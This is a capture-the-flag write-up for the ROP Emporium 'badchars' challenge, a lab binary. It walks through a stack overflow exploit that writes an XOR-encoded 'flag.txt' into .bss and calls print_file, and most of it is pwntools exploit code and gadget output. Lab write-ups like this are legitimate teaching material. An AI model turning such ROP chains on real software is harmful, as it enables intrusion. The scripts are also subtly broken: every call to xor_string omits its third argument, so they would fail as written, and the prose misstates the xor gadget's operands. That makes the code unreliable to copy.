---
title: "badchars"
date: 2026-12-21
platform: "ropemporium.com"
category: "pwn"
difficulty: "Hard"
points: 50
arch: "x86-64"
format: "ELF"
time: "1.5 hr"
minutes: 90
tags: ["rop", "write-what-where", "xor", "bss", "badchars"]
class: ["ROP"]
---
`file badchars`
![screenshot](/img/crackmes/badchars/79e4333063d019c0ee2be561d1c6fe26.png)

`checksec badchars`
![screenshot](/img/crackmes/badchars/f6a6971907e6a07b94f6ec34fbecffba.png)

we have 3 files in the .zip provided to us, here they are:
![screenshot](/img/crackmes/badchars/c9d720d7f97b4b2ccc0d7e2a7004ec58.png)

here is what we see upon launching the program:
![screenshot](/img/crackmes/badchars/9eb4edcac5322b117579c8f77c18518a.png)

the challenge tells us that we have to write our ROP chain to memory, meaning we will have to write to `.bss`. This challenge is very similar to the last which is `write4` but in this one we just have to encode bad characters so that our payload goes through

To find off the offset I sent in a custom cyclic payload:
`qkkkwkkkekkkrkkktkkkykkkukkkikkkpkkkokkklkkkmkkknkkkbhhhchhhzhhhshhh`

and found that the offset was 40 (just like in the previous challenges)

If we also inspect the `shared object` in pwndbg given to us, which is the `.so`, we can see this:

![screenshot](/img/crackmes/badchars/0008331c58117be830d4a92efda6f413.png)

there is a known vulnerable function called `pwnme` and a function `print_file` which we will use to print the flag 

now to the main file, if we also inspect it in gdb we can see this:

![screenshot](/img/crackmes/badchars/33faf62a45a75e98faa7d9dddd0588ee.png)

we can see the `print_file@plt` and the `pwnme@plt`, then also `usefulFunction` and `usefulGadgets`

the `pwnme` and `print_file` functions are loaded in the PLT which means that they are loaded from the `libbadchars.so` shared library

Now if we inspect the `usefulGadgets` function we can find these 2 instructions:
![screenshot](/img/crackmes/badchars/d4ee9368e9b10a086c05d10544799f0a.png)

there is a `mov [r13], r12` gadget which we may use to copy the `flag.txt` string into the virtual address space. There is also a `xor byte ptr [r15], r14b` gadget which XOR's a byte of %r14 with %r15

To get the flag in this challenge all we have to do is call the `print_file()` function with `flag.txt` as the first argument.

`flag.txt` does not exist in the binary so there is no way for us to call it organically

if we use the `pop r12; pop r13; ret` we can populate those registers with the appropriate values for us to obtain the flag

to avoid badcharacters we can use the `xor byte ptr [r15], r14b` gadget. 

The way we can do this is send the XORed version of `flag.txt` string with a key that will not cause any of the badchars to appear in the XORed version of the flag, and then XOR it again using the xor gadget to recover the original string.

But how do we know where we can write the `flag.txt`? I ran the `objdump -h badchars` command to see this output:
![screenshot](/img/crackmes/badchars/3a9f3bbfddf1f5d85df71ac60b175c1c.png)

`.bss` is not `readonly` meaning we can write to it

we can also use a command like `rabin2 -S badchars`

![screenshot](/img/crackmes/badchars/70021a97d16659850765d0a408fc5688.png)

we can see that we have read and write access and the size is 0x8 which is exacly the size of `flag.txt` string

and `.bss` itself contains uninitialized variables so that there will be no critical impact to the binary running if we put some stuff into it

so far our pwntools script can look something like this:

```python
from pwn import *

elf = context.binary = ELF("badchars")
rop = ROP(elf)

p = process(elf.path)

offset = 40

payload = b'A' * offset

p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()
```

now, we need to use ropper to find the `mov [r13], r12; ret;`, `pop r12; pop r13; pop r14; pop r15; ret;`, `xor byte ptr [r15], r14b` and other gadgets

`ropper -f badchars --search "mov [r13], r12"`

```bash
[INFO] File: badchars
0x0000000000400634: mov qword ptr [r13], r12; ret; 
```

`ropper -f badchars --search "pop r12; pop r13; pop r14; pop r15; ret"`

```bash
[INFO] File: badchars
0x000000000040069c: pop r12; pop r13; pop r14; pop r15; ret;
```

`ropper -f badchars --search "xor [r15], r14b; ret"`

```bash
[INFO] File: badchars
0x0000000000400628: xor byte ptr [r15], r14b; ret; 
```

So now, if we add all the gadgets, the `.bss` address, and the string we want to write in the `.bss` and a list of the badchars to our exploit, it will look something like this


```python
from pwn import *

elf = context.binary = ELF("badchars")
rop = ROP(elf)
p = process(elf.path)

offset = 40

# Gadgets

pop_r12_r15 = p64(0x40069c) # pop r12; pop r13; pop r14; pop r15; ret; 
mov = p64(0x400634) # mov qword ptr [r13], r12; ret;
xor = p64(0x400628) # xor byte ptr [r15], r14b; ret;

bss_addr = 0x601038
data = 'flag.txt'
badchars = ['x', 'g', 'a', '.']

payload = b'A' * offset

p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()
```

next, as I stated previously, to pass the `data` we need the XOR function:

```python
from pwn import *

elf = context.binary = ELF("badchars")
rop = ROP(elf)
p = process(elf.path)

def xor_string(string, key, badchars):
  xor_indxs = [i for i, c in enumerate(string) if c in badchars]
  out_bytes = bytes(
      ord(c) ^ key if c in badchars else ord(c) for c in string
  )
  return out_bytes, xor_indxs

offset = 40

# Gadgets

pop_r12_r15 = p64(0x40069c) # pop r12; pop r13; pop r14; pop r15; ret; 
mov = p64(0x400634) # mov qword ptr [r13], r12; ret;
xor = p64(0x400628) # xor byte ptr [r15], r14b; ret;

bss_addr = 0x601038
data = 'flag.txt'
badchars = ['x', 'g', 'a', '.']
xor_key = 2 # any key that wont produce output with badchars.

xoredstr, xor_offsets = xor_string(data, xor_key)

payload = b'A' * offset

p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()
```

now to implement the write primitive


```python
from pwn import *

elf = context.binary = ELF("badchars")
rop = ROP(elf)
p = process(elf.path)

def xor_string(string, key, badchars):
  xor_indxs = [i for i, c in enumerate(string) if c in badchars]
  out_bytes = bytes(
      ord(c) ^ key if c in badchars else ord(c) for c in string
  )
  return out_bytes, xor_indxs

offset = 40

# Gadgets

pop_r12_r15 = p64(0x40069c) # pop r12; pop r13; pop r14; pop r15; ret; 
mov = p64(0x400634) # mov qword ptr [r13], r12; ret;
xor = p64(0x400628) # xor byte ptr [r15], r14b; ret;

bss_addr = 0x601038 
data= 'flag.txt'
badchars = ['x', 'g', 'a', '.']
xor_key = 2 # Just pick a random key.

xoredstr, xor_offsets = xor_string(data, xor_key)

# Stage 1 - Write Data into the .bss

payload = b'A' * offset
payload += pop_r12_r15
payload += xoredstr # Populate r12 with the xored string.
payload += p64(bss_addr) # Populate r13 with .bss address.
payload += p64(0xdeadbeefdeadbeef) # Junk
payload += p64(0xdeadbeefdeadbeef) # Junk 
payload += mov # Preform the write.

p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()
```


and finally implement the inversion of the XOR operation and call the print_file for the flag:


```python
from pwn import *

elf = context.binary = ELF("badchars")
rop = ROP(elf)
p = process(elf.path)

def xor_string(string, key, badchars):
  xor_indxs = [i for i, c in enumerate(string) if c in badchars]
  out_bytes = bytes(
      ord(c) ^ key if c in badchars else ord(c) for c in string
  )
  return out_bytes, xor_indxs


offset = 40

# Gadgets

pop_r12_r15 = p64(0x40069c) # pop r12; pop r13; pop r14; pop r15; ret; 
mov = p64(0x400634) # mov qword ptr [r13], r12; ret;
xor = p64(0x400628) # xor byte ptr [r15], r14b; ret;
pop_rdi  = (rop.find_gadget(['pop rdi', 'ret']))[0]

bss_addr = 0x601038
data = 'flag.txt'
badchars = ['x', 'g', 'a', '.']
xor_key = 2 # Just pick a random key.

xoredstr, xor_offsets = xor_string(data, xor_key)

# Stage 1 - Write Data into the .bss

payload = b'A' * offset
payload += pop_r12_r15
payload += xoredstr # Populate r12 with the xored string.
payload += p64(bss_addr) # Populate r13 with .bss address.
payload += p64(0xdeadbeefdeadbeef) # Junk for r14
payload += p64(0xdeadbeefdeadbeef) # Junk for r15
payload += mov # Preform the write.

# Stage 2 - Inverse the XOR Operation

for indx in xor_offsets:
    payload += pop_r12_r15
    payload += p64(0xdeadbeefdeadbeef) # Junk for r12
    payload += p64(0xdeadbeefdeadbeef) # Junk for r13
    payload += p64(xor_key) # Populate r14 with the xor key.
    payload += p64(bss_addr + indx) # Populate r15 with a byte of the ciphertext
    payload += xor 

# Stage 3 - Call the print_file function

payload += p64(pop_rdi)
payload += p64(bss_addr)
payload += p64(elf.plt.print_file)

p.recvuntil(b'> ')
p.sendline(payload)
p.interactive()
```

and here is the result:
![screenshot](/img/crackmes/badchars/01d8833890d7c92c8338d5a3771910d1.png)
